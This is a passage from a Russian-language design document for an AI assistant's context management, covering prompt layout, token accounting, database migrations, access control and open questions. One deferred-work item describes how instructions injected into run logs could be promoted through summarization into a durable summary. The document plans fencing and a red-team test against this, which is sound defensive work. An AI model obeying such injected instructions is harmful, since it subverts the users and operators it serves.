- Если ДА → `connection.loadSession(agentSessionId)`; проверить `used` из `usage_update` (после регистрации подтипа) — если малый → тоже `session_reset=true`.

### Шаг 9. Window-fill check + tail-compaction decision
```
fill = usage_update.used  (preferred)
       OR provider_aware_field_sum  (fallback: Anthropic = input+cacheRead+cacheCreation;
                                            OpenAI-style = input ALONE, НЕ добавлять cached)
       OR prompt.length()/4  (last-resort)

if (fill > 0.7 × EFFECTIVE_INPUT_BUDGET) {
    // механизм 3.5.B: tail-compaction
    evict старые tool/agent RESULTS за пределами recency-window (последние N=5 ходов verbatim);
    все user-сообщения сохранить;
    v1: lossless детерминированная эвикция (БЕЗ LLM-summarization);
}
```

### Шаг 10. Сборка финального промпта (фиксированный layout §3.4)
`AssistantPromptBuilder.build(stablePrefix, byteStablePageContext, appendTail, history, question)` → рендер шаблона `runtime/assistant/assistant-prompt-template.{en,ru}.md`. Возвращает `(prompt, ChecksumUtil.sha256(prompt))`. Структура prefix-first, append-only.

### Шаг 11. Write prompt.md в workspace
`<workspaceRoot>/.hgsdlc/ask/<conversationId>/<askId>.prompt.md`. Только для run-scoped; для standalone sandbox — in-memory или временный файл. TTL + очистка `.hgsdlc/ask/*.prompt.md`.

### Шаг 12. Execute ask-turn (ACP)
- Path A (run-scoped, gate-wait): `acpRuntimePort.executeAskTurn(AskTurnRequest(run, gateId, codingAgent, workspaceRoot, prompt, stdoutPath, model, sessionId))` на per-run процессе.
- Path B (standalone): `assistantAcpPort.executeAskTurn(...)` на conversation-keyed sandbox-процессе.
- `AcpTurnPolicy.ASK_AGENT` = read-only (write denied — как в `GateAskService.EMPTY_ASK_AGENT_RESPONSE`).
- Stream `AssistantStreamEvent` (message/thought/tool_call/done/error/capacity) NDJSON через `StreamingResponseBody` (по одному JSON на строку + flush).
- `orTimeout` + `session/cancel` на `RuntimeException`.

### Шаг 13. Persist после успешного хода (атомарно)
Один `@Transactional` метод внешнего бина (НЕ `this.` — Spring-proxy):
- save `user_message`, `assistant_message` в `assistant_messages`.
- update `conversation.lastContextHash` (для hash-skip), `lastInputTokens` (window-fill), `agentSessionId` (если first-time / изменился), `lastActiveAt`, `resourceVersion++` (`@Version` optimistic lock).
- mark byte-stable elements as seen (если храним per-element hash).
- emit `done{stop_reason}`.

### Шаг 14. Abort / error / capacity
- Client-abort (`AbortController` → IOException/`ClientAbortException`): `acpRuntimePort.cancelTurn` / `assistantAcpPort.cancelAssistantTurn` (`session/cancel`). Хэши НЕ пишутся (нет partial-состояния).
- Capacity (`AcpProcessLimitReachedException` / `CapacityUnavailableException`): emit in-band `capacity{retry_after_seconds=10}` NDJSON-событие, НЕ пробрасывать на servlet-level (тогда `GlobalExceptionHandler` отдаст 503 JSON поверх NDJSON — сломает клиент).
- Error: `persistAgentError` + emit `error`.
- Пустой `stopReason` + пустой текст (claude-agent-acp #146 silent-fail) → трактовать явно как capacity/limit-условие, НЕ маскировать `done`.

### Идемпотентность
`withIdempotencyKey()` на ask/stream (как в `askGate`). Серверная идемпотентная таблица `(conversation_id, idempotency_key) → результат`. Не сохранять user-сообщение до успешного/окончательно-провального завершения хода. Для `ACP_TURN_ALREADY_ACTIVE` (две вкладки) → 409 Conflict БЕЗ записи в историю + advisory-lock по `conversation_id`.

---

## 5. Модель данных и миграции

### 5.1. Слои (гексагон)

- `domain/assistant/` — JPA-сущности (`@Entity`/`@Table`, `jakarta.persistence.*`, БЕЗ Spring/Jackson — ArchUnit `ArchitectureTest`). Value objects: `PageKey`, `ToolRef`.
- `application/assistant/` — `port/in` (`AssistantChatUseCase`, `AssistantStreamingUseCase`), `port/out` (`AssistantConversationRepository`, `AssistantMessageRepository`, `AssistantPageContextFetcher`, `AssistantAcpPort`, `AcpRuntimePort` — последний уже есть), `service` (`AssistantAskService`, `AssistantPageSkillResolver`, `AssistantPageContextAssembler`, `AssistantPromptBuilder`, `AssistantWindowAccountant`), `result` (`AssistantStreamEvent` — revive из backup). НЕ зависит от `adapters`/`jakarta.persistence`/`spring.web`.
- `adapters/persistence/assistant/` — Spring Data `JpaRepository` интерфейсы + `RepositoryImpl`.
- `adapters/rest/assistant/` — `AssistantController` (заменяет stub). Локальный `@ExceptionHandler` — см. §7.5 (конвенция нарушена `GlobalExceptionHandler`).
- `adapters/plugin/assistant/` — `AssistantAcpAdapter`, `AssistantPageContextAdapter`.
- `bootstrap/` — DI-конфиг.

### 5.2. Сущности

**`AssistantConversationEntity`** (`@Table=assistant_conversations`):
```
id UUID PK
owner_user_id VARCHAR(255) NOT NULL
team_id VARCHAR(255) NOT NULL                  -- tenant-scope (CVE-гигиена); cascade-purge при отзыве членства
coding_agent VARCHAR(64) NOT NULL
model_id VARCHAR(255)                          -- PIN per conversation (cache-scope + window)
agent_session_id TEXT                          -- кэш ACP sessionId; NULL после session-reset
sandbox_cwd TEXT                               -- для Path B standalone
prompt_language VARCHAR(8) NOT NULL
current_page_key VARCHAR(255)                  -- активная страница (управляет skill-routing)
run_id UUID                                    -- nullable; FK runs (+ON DELETE SET NULL); Path A
gate_id UUID                                   -- nullable
title TEXT
last_context_hash VARCHAR(64)                  -- whole-page-context hash (для byte-stable dedup-skip)
last_input_tokens BIGINT DEFAULT 0             -- window-fill с прошлого хода
effective_window BIGINT                         -- size из usage_update (dynamic per-model)
agent_session_valid BOOLEAN DEFAULT TRUE       -- сбрасывается при stop/timeout/restart процесса
created_at TIMESTAMPTZ NOT NULL
last_active_at TIMESTAMPTZ NOT NULL
resource_version BIGINT DEFAULT 0              -- @Version optimistic lock
UNIQUE(owner_user_id, current_page_key)        -- одна беседа на пользователя на scoped-страницу
```

**`AssistantMessageEntity`** (`@Table=assistant_messages`):
```
id UUID PK
conversation_id UUID NOT NULL                  -- FK + ON DELETE CASCADE
sequence_no INT NOT NULL                       -- для упорядочивания + recency-window
role VARCHAR(16) NOT NULL                      -- user / assistant / tool
content TEXT NOT NULL                          -- для tool: tool_name+digest, не blob
tool_name VARCHAR(64)                          -- nullable
tool_digest VARCHAR(64)                        -- nullable; content-addressed cache key
summary_status VARCHAR(16) DEFAULT 'LIVE'      -- LIVE / SUMMARIZED / EVICTED (для L3, отложено)
page_key VARCHAR(255)                          -- на какой странице был ход
input_tokens BIGINT                            -- snapshot TokenUsage на момент хода
cache_read_input_tokens BIGINT
cache_creation_input_tokens BIGINT
created_at TIMESTAMPTZ NOT NULL
INDEX(conversation_id, sequence_no)
```

**`AssistantPageContextElementEntity`** (опционально, для per-element hash-skip; `@Table=assistant_page_context_elements`):
```
conversation_id UUID NOT NULL                  -- PK часть
page_key VARCHAR(255) NOT NULL
element_kind VARCHAR(32) NOT NULL              -- flow_yaml / artifact / node_log / audit / code_tree / ...
element_locator TEXT NOT NULL                  -- напр. 'flows/<id>@v3', 'runs/<id>/nodes/<execId>/log'
content_hash VARCHAR(64) NOT NULL              -- SHA-256 нормализованного контента (byte-stable only)
last_seen_offset BIGINT                        -- для append-heavy (вместо hash): offset/cursor
size_tokens_approx INT
last_seen_at TIMESTAMPTZ
PRIMARY KEY(conversation_id, page_key, element_kind, element_locator)
```

Эта таблица НЕ хранит тела — только hash/locator/size. Blast-radius CVE минимален.

### 5.3. Миграции (Liquibase)

**Нумерация**: текущий максимум на ветке — `089-mcp-secret-history.sql`. Prior-art 088-092 НЕ переиспользовать номерами (088/089 заняты MCP). Новые начинаются с `090`. ВАЖНО: в `db/changelog/` уже есть дубликат файлового номера (`083-scm-providers.sql` и `083-acp-runtime.sql`) — работает только потому, что Liquibase ключует по changeset id, не по имени файла. Правило: перед выбором номера — `git log --all -- 'backend/src/main/resources/db/changelog/09*'` для проверки коллизий на других ветках.

**H2-правило** (memory `h2-migration-multi-add-column`): один `ADD COLUMN` на `ALTER` (H2 в test-профиле reject'ит PostgreSQL comma-form). Все новые миграции используют чистый `CREATE TABLE` — H2-safe.

**Каждый файл регистрируется в `db/changelog/db.changelog-master.yaml`** (Hibernate в режиме `validate` — без регистрации bootRun не стартует).

**090-assistant-conversations.sql** (`--changeset hgd:090-assistant-conversations`):
```sql
CREATE TABLE assistant_conversations (
    id UUID NOT NULL PRIMARY KEY,
    owner_user_id VARCHAR(255) NOT NULL,
    team_id VARCHAR(255) NOT NULL,
    coding_agent VARCHAR(64) NOT NULL,
    model_id VARCHAR(255),
    agent_session_id TEXT,
    sandbox_cwd TEXT,
    prompt_language VARCHAR(8) NOT NULL,
    current_page_key VARCHAR(255),
    run_id UUID,
    gate_id UUID,
    title TEXT,
    last_context_hash VARCHAR(64),
    last_input_tokens BIGINT DEFAULT 0,
    effective_window BIGINT,
    agent_session_valid BOOLEAN DEFAULT TRUE,
    created_at TIMESTAMP WITH TIME ZONE NOT NULL,
    last_active_at TIMESTAMP WITH TIME ZONE NOT NULL,
    resource_version BIGINT DEFAULT 0
);
CREATE INDEX ix_assistant_conversations_owner ON assistant_conversations(owner_user_id);
CREATE INDEX ix_assistant_conversations_run ON assistant_conversations(run_id);
```

**091-assistant-messages.sql** (`--changeset hgd:091-assistant-messages`):
```sql
CREATE TABLE assistant_messages (
    id UUID NOT NULL PRIMARY KEY,
    conversation_id UUID NOT NULL,
    sequence_no INT NOT NULL,
    role VARCHAR(16) NOT NULL,
    content TEXT NOT NULL,
    tool_name VARCHAR(64),
    tool_digest VARCHAR(64),
    summary_status VARCHAR(16) DEFAULT 'LIVE',
    page_key VARCHAR(255),
    input_tokens BIGINT,
    cache_read_input_tokens BIGINT,
    cache_creation_input_tokens BIGINT,
    created_at TIMESTAMP WITH TIME ZONE NOT NULL,
    FOREIGN KEY (conversation_id) REFERENCES assistant_conversations(id) ON DELETE CASCADE
);
CREATE INDEX ix_assistant_messages_conv ON assistant_messages(conversation_id, sequence_no);
```

**092-assistant-page-context-elements.sql** (`--changeset hgd:092-assistant-page-context-elements`, опционально для per-element hash-skip):
```sql
CREATE TABLE assistant_page_context_elements (
    conversation_id UUID NOT NULL,
    page_key VARCHAR(255) NOT NULL,
    element_kind VARCHAR(32) NOT NULL,
    element_locator TEXT NOT NULL,
    content_hash VARCHAR(64),
    last_seen_offset BIGINT,
    size_tokens_approx INT,
    last_seen_at TIMESTAMP WITH TIME ZONE NOT NULL,
    PRIMARY KEY (conversation_id, page_key, element_kind, element_locator)
);
```

### 5.4. Замена stub AssistantController

Новый `AssistantController`:
- `POST /api/assistant/conversations` — create (owner, coding_agent, page_key, run_id?, gate_id?).
- `POST /api/assistant/conversations/{id}/ask/stream` → `application/x-ndjson` через `StreamingResponseBody` (по одному `AssistantStreamEvent` JSON на строку + flush). Cherry-pick из backup.
- `GET /api/assistant/conversations/{id}/messages` — история.
- Старый `POST /api/assistant/chat` — тонкая делегация для back-compat (frontend `useAssistantChat` 'stub'-mode), пока не переведён на новый контракт.
- Record-типы инлайн в классе (конвенция `CLAUDE.md`).
- `@ExceptionHandler` локально — см. оговорку §7.5 (конвенция фактически нарушена `GlobalExceptionHandler`).

---

## 6. Reconciliation с prior art (089 vs 092)

### 6.1. Что было в prior art

**Стадия 1 — chunk-table (миграция 089, закоммичено в `d9575391`)**:
- Таблица `assistant_context_chunks` с PK `(conversation_id, chunk_hash=SHA-256(content))`, колонки `chunk_text`/`last_seen_input_tokens`/`injected_count`.
- `AssistantAskService`: до вызова агента — upsert текущего чанка, evict до `CONTEXT_CHUNK_CAP=32`, для каждого чанка проверка `prevInputTokens − chunk.lastSeen >= 0.5 × window(model)` ⇒ stale ⇒ собрать блок `{REFRESHED_CONTEXTS_SECTION}` и подать в промпт; после turn'а — обновить `last_input_tokens` из `onUsage` и проштамповать инъецированные чанки.
- Окно — статический `ContextWindowRegistry` per agent (claude/codex 200k, qwen 131k, gigacode 128k). `STALE_WINDOW_FRACTION=0.5`.
- Шаблон: `{ACTIVE_CONTEXT_SECTION}` / `{REFRESHED_CONTEXTS_SECTION}` / `{CONVERSATION_HISTORY_SECTION}` / `{QUESTION}`.

**Стадия 2 — dedup-skip (миграция 092, НЕ закоммичено — `stash@{0}`)**:
- Всё удалено (chunk-table, `ContextWindowRegistry`, `REFRESHED_CONTEXTS_SECTION` слот).
- Заменено на одну колонку `assistant_conversations.last_context_hash`.
- Логика ~6 строк: `sha256(active_context) == lastContextHash` ⇒ подать `null` (не растить промпт), иначе подать целиком и обновить хэш.
- Шаблон потерял слот `{REFRESHED_CONTEXTS_SECTION}`.

### 6.2. Почему window-fill заменили на dedup-skip

Из дизайн-доки `d9575391 docs/assistant/assistant-simplification-requirements.md` §Б1/§Б2:

**Б1 — multi-chunk таблица избыточна при скопе «только текущая страница».** Если re-injection только когда-либо покрывает текущую страницу, hash-механизм «merely duplicates active_context, which is already sent on every ask», и multi-chunk `assistant_context_chunks` «is redundant». Команда down-scop'ула до 092 (один hash, skip-if-same), чтобы удалить сложность.

**Б2 — весь window-fill держался на двух НЕверифицированных provider-dependent предпосылках**:
1. ACP `session resume` удерживает контекст именно страниц между ходами.
2. `onUsage.inputTokens` — кумулятивный request size.

Для Anthropic-cached агентов `input_tokens` — лишь дельта (new/uncached), bulk истории в `cache_read/cache_creation_input_tokens`, бэкенд их не суммирует корректно ⇒ порог `0.5 × window` считался неверно, пришлось вручную суммировать все input-поля (хрупко). B2 выяснила это, но верификации против реального claude-agent-acp так и не было (см. §7.1).

### 6.3. Что переиспользовать, что отбросить

| Из prior art | Вердикт | Обоснование |
|---|---|---|
| **Миграция 089 (chunk-table + `0.5×window` re-injection)** | ОТОБРОСИТЬ | Команда уже заплатила за упрощение. Re-introducing — повтор отвергнутого решения. Плюс: append-heavy фиды флипают hash каждый ход (О5); chunk-table хранит `chunk_text` (CVE blast radius); `0.5×window` на RAW-окне без резерва; предпосылки Б2 не верифицированы. |
| **Миграция 092 (single `last_context_hash`, dedup-skip)** | ПЕРЕИСПОЛЬЗОВАТЬ (с уточнениями) | Минимален, cache-friendly (section либо есть целиком и byte-identical, либо пропускается — никогда не переизлучается/переупорядочивается). Hash = ключ dedup-fetch. Уточнения: (1) применять только к byte-stable элементам; (2) не путать с staleness (механизм 3.5.A развязывает); (3) хранить per-element hashes (091-таблица), не только whole-context. |
| **`ContextWindowRegistry`** | ПЕРЕИСПОЛЬЗОВАТЬ (parameterise) | per-(codingAgent, model) окно: claude=200k, qwen=131k, gigacode=128k, codex=200k, DEFAULT=200k. Расширить полем `cachingProfile ∈ {anthropic-explicit, google-implicit, none}` для будущего direct-API. Preferred — agent-reported `size` из `usage_update`. |
| **`AssistantPromptBuilder` (плоский шаблон)** | ПЕРЕИСПОЛЬЗОВАТЬ (с разделением каналов) | Шаблонная механика OK; НО заменить плоскую `.replace({ACTIVE_CONTEXT_SECTION}, ...)` на layout с spotlighting fencing (system-role = trusted instructions; data-role = page content). |
| **ACP-транспорт (`AssistantAcpAdapter`, `AcpClientSideConnection`)** | ПЕРЕИСПОЛЬЗОВАТЬ без правок | NDJSON-фрейминг, `session/new|load|prompt|cancel`, requestHandlers (fs/permission), `ASK_AGENT` read-only, `orTimeout`, `activeTurn` CAS — всё зрелое. |
| **`AssistantStreamEvent` + `StreamingAssistantTurnListener`** | ПЕРЕИСПОЛЬЗОВАТЬ | Cherry-pick из backup: `message`/`thought`/`tool_call`/`tool_call_update`/`done`/`error`/`capacity`. |
| **`AssistantAcpPort`/`AssistantAcpAdapter` (conversation-keyed sandbox)** | ПЕРЕИСПОЛЬЗОВАТЬ | Для Path B standalone. Отдельный process-map + capacity budget (НЕ `AcpProcessManager` — он жёстко по `runId`). |
| **`computeNewLastInputTokens` (sum input+cacheRead+cacheCreation+cached)** | ОТОБРОСИТЬ как есть | Комментарий «collapses to inputTokens in both cases» ЛОЖЬ для OpenAI-style (double-count). Заменить на provider-aware: Anthropic = input+cacheRead+cacheCreation; OpenAI-style = input ALONE. Preferred — `usage_update.used`. |
| **`{REFRESHED_CONTEXTS_SECTION}` слот** | ОТОБРОСИТЬ | Cache-hostile отдельный слот над историей. Заменить на фиксированный prefix-first layout (§3.4). |

### 6.4. Центральный урок prior art

**Разделять dedup (byte-equal — hash-skip, backend fetch-cost) и staleness (агент забыл — явная re-injection после session-reset).** Это разные проблемы, решаемые разными механизмами. 089 смешивала их через `0.5×window` token-lag; 092 упростила до dedup, потеряв staleness-обработку. Рекомендуемый механизм (§3.5) вводит оба слоя явно: hash-skip для byte-stable + принудительный re-feed при `session_reset`.

---

## 7. Открытые вопросы и решения на будущее

### 7.1. Блокирующие smoke-проверки (до имплементации)

**S1. Удерживает ли ACP `session/load` собранный `AgentPromptBuilder`-контекст рана между ходами?** Path A (run-scoped resume) и весь тезис «крупные элементы НЕ ре-инжектить» держатся на этом. В коде НЕТ доказательства — `loadSession(cwd, mcpServers=List.of(), sessionId)` просто шлёт RPC. claude-agent-acp (внешний) выполняет собственную compaction; большой собранный prompt.md законченной AI-ноды — prime eviction candidate.
- **Smoke**: против `npx -y @agentclientprotocol/claude-agent-acp` — после `session/prompt` с большим текстом → завершить ход → `session/load` → проверить что осталось (в т.ч. после tool-call'ов, триггерящих compaction).
- **Fallback если НЕТ**: Path A обязан ре-инжектить HOT-блок (flow outline + релевантный log-tail) явно, как Path B; «ре-инъекция не нужна» отбрасывается.

**S2. `mcpConfigFingerprint` молча убивает процесс рана.** `AcpRuntimeAdapter.executeAskTurn:96` зовёт 2-аргументный `ensureRunProcess(run, codingAgent)` с fingerprint=`""`. AI-ноды стартуют процесс с реальным fingerprint (`materializeMcpConfig`). `AcpProcessManager.ensureRunProcess` при несовпадении УДАЛЯЕТ живой процесс (`destroy + persistStopped("MCP configuration changed")`). Для проектов с MCP-серверами (миграции 087-089 — active feature) Path A ask-ход убивает run-процесс → session/load на свежем процессе теряет контекст.
- **Smoke**: gate-ask на MCP-flow.
- **Решение до impлементации**: `AskTurnRequest` должен нести fingerprint run-процесса (читать из маркера процесса), либо `ensureRunProcess` для ask-хода не должен убивать процесс при fingerprint-расхождении.

**S3. Эмитит ли claude-agent-acp `usage_update` (used/size)?** Stabilized RFD (Completed 2026-06-05). Сегодня `@JsonSubTypes` не имеет этого подтипа → падает в `Unknown`.
- **Smoke**: залогировать все session/update notifications в raw JSON. Если `usage_update` приходит — добавить `@JsonSubTypes.Type` и брать `used`/`size` как авторитетный window-fill (обходит всю Anthropic-vs-OpenAI ловушку).
- **До smoke**: fallback на provider-aware field-sum + `chars/4`.

**S4. Path A доступна только при активном gate-wait.** `detectGateContext` для `/run-console` БЕЗ текущего гейта ОТКАТЫВАЕТСЯ в `'stub'` → Path B без контекста рана. Backend `GateAskService.resolveAskSessionContext:427` жёстко требует `gateId`. У упавшего/завершённого/command-only/early-failed рана НЕТ открытого гейта → самый ценный сценарий («разобрать упавшую ноду») попадает в Path B.
- **Решение**: явно выделить gate-free Path A' с собственной backend-резолюцией сессии (обобщение `findAvailableAiSessionExecutions` из `GateAskService` — СЕГОДНЯ фильтрует только `NodeExecutionStatus.SUCCEEDED && NodeKind.AI && agentSessionId!=null`, т.е. FAILED AI-нода намеренно исключена; для run-debug надо выбирать целевую ноду по nodeId/executionId из локатора страницы, включая FAILED). Frontend-mode не должен падать в `'stub'` при отсутствии гейта.

**S5. `executeAskTurn` требует non-null sessionId → command-only/early-failed раны не работают.** `AcpRuntimeAdapter:92-95` бросает `ACP_ASK_SESSION_MISSING` при пустом `sessionId`. Для flow без AI-нод или рана упавшего до первой AI-ноды — `sessionId` пуст вообще → Path A падает 422.
- **Решение**: в `ResolveAssistantContext` явная ветка — runId present + нет resumable AI-сессии → Path A' (sandbox-сессия с ре-инжектом log-tail целевой ноды через `NodeLogService` + FlowModel, под `requireRunView`). НЕ деградировать к Path B без run-context.

### 7.2. Архитектурные решения (явно зафиксировать)

**A1. Transport v1: ACP, не direct-API.** На ACP `cache_control` breakpoint'ы недоступны → экономика Anthropic prompt-caching напрямую недостижима. Хэш-механизм = cache-friendly раскладка (для внутреннего кэша Claude Code) + fetch-dedup. Если в roadmap'е появится direct-API Messages-адаптер — layout §3.4 раскрывается полностью (cache_control breakpoint'ы на конце STABLE PREFIX и на конце byte-stable page-context).

**A2. Run-scoped single-flight.** `AcpClientSideConnection.activeTurn` CAS = один активный ход на процесс; `AcpProcessManager` ключует по `runId` → один ход на ВЕСЬ run для ВСЕХ conversation/пользователей. Для gate-страниц безопасно (ран в `gate_wait`, нода idle). Для run-console/flow-debug ВО ВРЕМЯ исполнения AI-ноды — ask-ход нарывается на `ACP_TURN_ALREADY_ACTIVE`.
- **Решение**: декларировать в UX (run-scoped conversation = single-flight per run); на старте второго хода возвращать структурированное `capacity`-событие с `retry_after` и owner-info. Либо — если нужна параллельность — mint per-conversation agent session вместо per-run (явно пожертвовав KV-cache run'а).

**A3. Cross-tenant RBAC на assistant-surface.** Привязка conversation к runId без `requireRunView` переоткрывает известную CVE. Дополнительно: один и тот же run может быть доступен нескольким легитимным членам team — у каждого свой conversation, никакого переиспользования/общего team-кэша.
- **Решение**: `requireRunView` на каждом assistant-path (list, bind, stream/ask, каждый tool-call если tool-enabled). `team_id` на `assistant_conversations`, наследовать от `run.project.teamId`. Cascade-purge при отзыве team-членства. АрхUnit-ассерт: ни один `@PostMapping` под `/api/assistant/**`, принимающий `runId`, не читает репозиторий без `AuthorizationService`. Краснокомандный e2e_v2: cross-team `runId` → 403/404.

**A4. Идемпотентность на ask/stream.** `withIdempotencyKey()` (как `askGate`). Серверная идемпотентная таблица `(conversation_id, idempotency_key) → результат`. Advisory-lock по `conversation_id` на время хода. `ACP_TURN_ALREADY_ACTIVE` → 409 Conflict БЕЗ записи в историю.

**A5. Атомарность персиста состояния хода.** Вынести финализацию (save сообщений + update conversation) в ОТДЕЛЬНЫЙ внешний `@Transactional` метод (через прокси/бин, НЕ `this.` — self-invocation обходит Spring-proxy). Кэшировать `agentSessionId` атомарным `UPDATE ... WHERE agent_session_id IS NULL`, не read-modify-write. Retry `OptimisticLockException` с перечитыванием conversation.

### 7.3. Отложенные решения (v2+)

**D1. LLM-summarization tier (L3).** Когда lossless эвикция (tail-compaction) перестаёт справляться — LLM-суммаризация старых ходов. Требования (из ресёрча):
- Cheap model (Haiku/Qwen-mini-класс).
- Переиспользование ГЛАВНОГО system-prefix+tools беседы + appending summarization-instruction как trailing user-message (НЕ отдельный «summarization assistant» system-prompt — ~98% cache-miss).
- Структурированный multi-section prompt (intent/concepts/files/errors/ALL-user-messages-verbatim/pending/current) по образцу Claude Code 9-section.
- Отдельный sandbox-ACP-процесс (НЕ контаминировать AI-сессию рана).
- Trigger ≥ 60-70% EFFECTIVE-бюджета, summary-budget bounded ниже создаваемого headroom — иначе infinite-compaction-loop.
- Никогда LLM-суммаризовать логи/audit (теряет line-number'ы, критичные для debugging) — только детерминированный tail+filter.
- **Никогда не подавать суммаризатору tool/agent-RESULT-ходы, читавшие untrusted run-данные** (02 P0.11): суммаризация PROMOTE'ит injected контент из однотurnового ACTIVE-блока в durable stable-prefix COLD-саммари, читаемый каждым последующим ходом, а исходный инъецированный ход к тому же эвикчен и не виден в UI. Fence'ить tool-output (`<page_data>`+base64 для high-risk) ДО персиста в `assistant_messages`; краснокомандный e2e (лог с инъекцией → multi-turn → саммари чист).
- **Per-turn RBAC в суммаризаторе** (02 P1.17): беседа может ссылаться на несколько `runId` (runA свой + runB чужой через локатор), а `conversation.run_id` фиксируется один раз; `requireRunView` обязан проверяться на каждый ход, читающий run-контекст, а не по `conversation.run_id`. Требует `run_id`/`run_ref` на `AssistantMessageEntity`, либо by-reference хранение (только digest+locator, тело перечитывается из RBAC-проверенного source). `team_id` на `assistant_cold_summary`. Оба пункта — hard prerequisite ДО включения D1; v1 не суммаризует, поэтому риск спит.

**D2. Tool-enabled режим (lazy fetch через инструменты).** Крупные элементы НЕ подаются в промпт; агент тянет по необходимости через инструменты (`get_node_log`/`get_audit`/`get_flow`/...).
- Tier-1: `fs/read_text_file` над run-workspace (бесплатно) — НО `handleReadTextFile` грузит ВЕСЬ файл через `Files.readAllLines` (OOM на больших логах), и обходит `AgentLogParser`/редакцию. Не годится как есть.
- Tier-2: новый read-only stdio MCP-сервер `HgsdlcQueryMcpServer` для DB-only данных (audit/flow-catalog/benchmark/autonomy).
- Блокер: `mcpConfigFingerprint` — изменение fingerprint УБИВАЕТ процесс рана (см. S2). Tier-2 MCP нельзя внедрить в run-scoped ACP-процесс, не убив его → только на Path B standalone процессе.
- Требует `requireRunView` на КАЖДОМ tool-call'е (handler — stateless lambda без user/AuthorizationService; path-jail ≠ tenant-RBAC).

**D3. Direct-API Anthropic Messages адаптер.** Разблокирует полную экономику prompt-caching (`cache_control` breakpoint'ы, ~0.1× cache-read). Либо ACP без кэша, либо direct API без Claude Code сессии. Решение — после оценки стоимости миграции.

**D4. Per-page skill publication pipeline.** v1 — classpath-bundled markdown (`runtime/assistant-skills/<page>.md`, по образцу `prompt-texts.{en,ru}.yaml`). v2 — `SkillVersion` каталог с `lifecycle_status`+publication-pipeline. Routing-eval фикстуры в CI.

### 7.4./frontend wire — hard prerequisite

**До любой backend-механики**: протянуть контракт активного контекста страницы из фронта.
- `useCurrentPageContext` (новый хук): собирает `pageKey` + дескриптор (ids, таб, фильтры, last-seen offset/cursor). Привязать к `useAssistantMode`.
- Расширить `sendAssistantMessage` — включить `pageKey` + `pageContextRef` + `conversationId` в тело.
- `streamRequest` (новый transport): `fetch + ReadableStream` NDJSON с Bearer из `TOKEN_KEY` (НЕ `EventSource` — GET-only; НЕ `apiRequest` — возвращает `Promise<T>`, не стримит).
- CI-чек: каждый домен+фича из `frontend/src/domains` имеет entry в page→context-skill map.
- На run/gate-страницах оверлей сегодня использует `/gates/{id}/ask` с персистом в `gate_chat_messages`. Новый путь вводит `/conversations/{id}/ask/stream` с персистом в `assistant_messages`. Решить: либо унифицировать (deprecate `askGate` для оверлея, мигрировать `gate_chat_messages`→`assistant_messages`), либо явно two-store с hydration. Не плодить два транспорта и две таблицы молча.

### 7.5. Конвенция @ExceptionHandler

`CLAUDE.md` говорит «`@ExceptionHandler` локально в контроллере, не глобальный `@ControllerAdvice`». Реальность: `GlobalExceptionHandler.java` — `@RestControllerAdvice`, уже мапит `ValidationException`→400, `CapacityUnavailableException`→503, `AcpProcessLimitReachedException`→409. Текущий stub `AssistantController` явно на него полагается. `ArchitectureTest` НЕ проверяет это правило.
- **Решение**: принять эксплицитное решение — пользоваться существующим `GlobalExceptionHandler` и убрать из дизайна требование «локально», либо обновить `CLAUDE.md`. Для `/ask/stream` — обрабатывать `ClientAbortException`/`IOException`/`CapacityUnavailableException` ВНУТРИ сервиса (in-band NDJSON-событие), не выпускать на servlet-level.

### 7.6. Наблюдаемость

- Логировать `cache_read_input_tokens`/`cache_creation_input_tokens` отдельно (через `TokenUsageCaptureService` — он уже есть) — измерять, что префикс реально кэшируется. Если `cache_read` стабильно 0 на повторных ходах — prefix не стабилен.
- Логировать расхождение agent-reported `size` vs `ContextWindowRegistry`.
- `AssistantCompactionRunEntity` (если L3) — аудит компактизаций (`trigger_reason`, `input_token_fill`, `window_size`, `effective_budget`, `turns_victimized`).
- Метрика: «assistant turn cost» (tokens × price) per conversation, с кливом cache-read vs cache-write vs uncached.

---

## Краткое резюме для команды

1. **Idea #4 (менять оффсет) — убить.** Это самое cache-hostile действие. Layout фиксированный prefix-first, append-only.
2. **Idea #5 (re-feed at 50%) — переосмыслить.** Разделить dedup (hash-skip для byte-stable) и staleness (re-feed после session-reset). Tail-compaction при window-fill > EFFECTIVE-бюджета — lossless эвикция в v1.
3. **Idea #3 (хэшировать крупные) — только byte-stable.** Append-heavy (логи/audit) — tail+delta, не hash.
4. **Idea #2 (~262k) — неверно.** per-agent ContextWindowRegistry: claude=200k, qwen=131k, gigacode=128k. Preferred — `usage_update.size`.
5. **Idea #1 (per-page skills) — works.** Новая категория (не смешивать с coding-agent skills), детерминированный map, CI-lint.
6. **Hard prerequisite**: RBAC (`requireRunView` на каждом чтении run-context) + frontend wire (pageKey + pageContextRef) + регистрация `usage_update` подтипа.
7. **Не реанимировать 089 chunk-table.** Переиспользовать 092 dedup-skip (с уточнениями) + `ContextWindowRegistry` + ACP-транспорт + `AssistantStreamEvent`.
8. **Smoke-блокеры** (§7.1) — выполнить ДО имплементации: ACP `session/load` retention, `mcpConfigFingerprint` конфликт, `usage_update` эмиссия, Path A для не-gate-страниц, command-only flows.
